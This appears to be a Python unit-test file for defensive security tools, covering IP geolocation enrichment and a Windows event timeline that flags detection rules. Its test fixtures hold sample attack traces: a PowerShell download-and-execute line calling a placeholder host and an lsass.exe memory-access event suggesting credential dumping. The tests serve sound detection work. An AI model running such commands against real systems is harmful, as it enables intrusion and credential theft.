#!/usr/bin/env python3
"""Unit tests for security-automation-tools (enrichment and timeline)."""
import csv
import datetime as dt
import io
import os
import sys
import unittest

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools", "enrichment"))
sys.path.insert(0, os.path.join(REPO_ROOT, "tools", "timeline"))

import enrich  # noqa: E402
import timeline  # noqa: E402


class TestEnrich(unittest.TestCase):
    def test_classify_ranges(self):
        self.assertEqual(enrich.classify("10.0.0.5"), "private IP - no geolocation")
        self.assertEqual(enrich.classify("172.16.4.12"), "private IP - no geolocation")
        self.assertEqual(enrich.classify("192.168.1.50"), "private IP - no geolocation")
        self.assertEqual(enrich.classify("127.0.0.1"), "loopback - no geolocation")
        self.assertEqual(enrich.classify("::1"), "loopback - no geolocation")
        self.assertEqual(enrich.classify("169.254.169.254"), "link-local - no geolocation")
        self.assertEqual(enrich.classify("192.0.2.10"), "RFC5737 TEST-NET - geo not meaningful")
        self.assertEqual(enrich.classify("198.51.100.20"), "RFC5737 TEST-NET - geo not meaningful")
        self.assertEqual(enrich.classify("203.0.113.10"), "RFC5737 TEST-NET - geo not meaningful")
        self.assertEqual(enrich.classify("100.64.0.1"), "reserved/non-global IP - no geolocation")
        self.assertEqual(enrich.classify("not-an-ip"), "invalid IP - skipped")
        self.assertEqual(enrich.classify("8.8.8.8"), "")

    def test_no_http_calls_for_non_routable_ips(self):
        calls = []

        def fake_requester(batch):
            calls.append(list(batch))
            return []

        rows = enrich.enrich(
            ["10.0.0.1", "172.16.0.1", "192.168.1.1", "127.0.0.1", "169.254.169.254", "203.0.113.10"],
            requester=fake_requester,
        )
        self.assertEqual(calls, [])
        self.assertEqual(len(rows), 6)
        self.assertTrue(all(r["status"] == "skipped" for r in rows))

    def test_filters_private_and_chunks_batches_of_100(self):
        calls = []

        def fake_requester(batch):
            calls.append(list(batch))
            return [
                {
                    "query": ip,
                    "status": "success",
                    "country": "United States",
                    "isp": "Example ISP",
                    "proxy": False,
                    "hosting": False,
                }
                for ip in batch
            ]

        public_ips = [f"8.8.{i // 250}.{(i % 250) + 1}" for i in range(205)]
        mixed = ["192.168.0.10", "203.0.113.5"] + public_ips + ["10.1.1.1", "8.8.0.1"]
        rows = enrich.enrich(mixed, requester=fake_requester)

        self.assertEqual([len(c) for c in calls], [100, 100, 5])
        for batch in calls:
            for ip in batch:
                self.assertEqual(enrich.classify(ip), "")
        self.assertEqual(len(rows), 208)
        self.assertEqual(rows[0]["status"], "skipped")
        self.assertEqual(rows[1]["status"], "skipped")
        self.assertEqual(rows[-1]["status"], "skipped")
        self.assertEqual(rows[2]["status"], "ok")

    def test_csv_quoting_with_commas_in_isp(self):
        def fake_requester(batch):
            return [
                {
                    "query": "35.155.135.6",
                    "status": "success",
                    "country": "United States",
                    "isp": "Amazon.com, Inc.",
                    "proxy": False,
                    "hosting": True,
                }
            ]

        rows = enrich.enrich(["35.155.135.6", "203.0.113.10"], requester=fake_requester)
        csv_text = enrich.format_output(rows, fmt="csv")
        parsed = list(csv.reader(io.StringIO(csv_text)))
        self.assertEqual(len(parsed), 3)
        self.assertEqual(parsed[0], ["ip", "country", "isp", "proxy", "hosting", "status", "note"])
        self.assertEqual(len(parsed[1]), 7)
        self.assertEqual(parsed[1][2], "Amazon.com, Inc.")


class TestTimeline(unittest.TestCase):
    def _mk_event(self, ts_str, eid, user="", ip="", img="", target_img="", msg=""):
        return {
            "@timestamp": ts_str,
            "_ts": dt.datetime.fromisoformat(ts_str.replace("Z", "+00:00")),
            "winlog.event_id": str(eid),
            "event.code": str(eid),
            "winlog.event_data.TargetUserName": user,
            "winlog.event_data.IpAddress": ip,
            "winlog.event_data.Image": img,
            "winlog.event_data.TargetImage": target_img,
            "message": msg,
        }

    def test_rule_aware_triggers_r2_r6b_r7_r3(self):
        events = [
            self._mk_event("2026-12-04T02:00:00Z", "4776", user="labuser"),
            self._mk_event("2026-12-04T02:00:10Z", "4625", user="labuser", ip="192.168.12.20"),
            self._mk_event(
                "2026-12-04T02:00:20Z",
                "4104",
                user="labuser",
                msg="IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')",
            ),
            self._mk_event(
                "2026-12-04T02:00:30Z",
                "4698",
                user="SYSTEM",
                msg="<Task><Command>powershell.exe</Command></Task>",
            ),
            self._mk_event(
                "2026-12-04T02:02:00Z",
                "10",
                img=r"C:\Temp\dumper.exe",
                target_img=r"C:\Windows\System32\lsass.exe",
                msg="TargetImage: lsass.exe GrantedAccess: 0x1010",
            ),
        ]

        self.assertEqual(timeline.event_id(timeline.find_trigger(events, "R3")), "4625")
        self.assertEqual(timeline.event_id(timeline.find_trigger(events, "R2")), "4104")
        self.assertEqual(timeline.event_id(timeline.find_trigger(events, "R2a")), "4104")
        self.assertEqual(timeline.event_id(timeline.find_trigger(events, "R6b")), "4698")
        self.assertEqual(timeline.event_id(timeline.find_trigger(events, "R7")), "10")

    def test_clean_english_output_and_gaps(self):
        events = [
            self._mk_event("2026-12-04T02:00:00Z", "4776", user="labuser"),
            self._mk_event("2026-12-04T02:00:10Z", "4104", msg="Invoke-Expression $x"),
            self._mk_event("2026-12-04T02:01:30Z", "1", img=r"C:\Windows\System32\cmd.exe"),
        ]
        out = timeline.build_timeline(events, rule="R2", alert_id="R2-test-001", gap=60, stats=True)
        self.assertIn("alert: R2-test-001 (R2)", out)
        self.assertIn("trigger: 2026-12-04T02:00:10+00:00 | id=4104", out)
        self.assertIn("summary: 3 events in window", out)
        self.assertIn("gaps >= 60s: 1", out)
        self.assertIn("GAP delta=80.0s", out)
        for forbidden in ("ket luan", "trong cua so", "truoc", "TP (PowerShell keyword benign)", "shell that"):
            self.assertNotIn(forbidden, out)


if __name__ == "__main__":
    unittest.main()
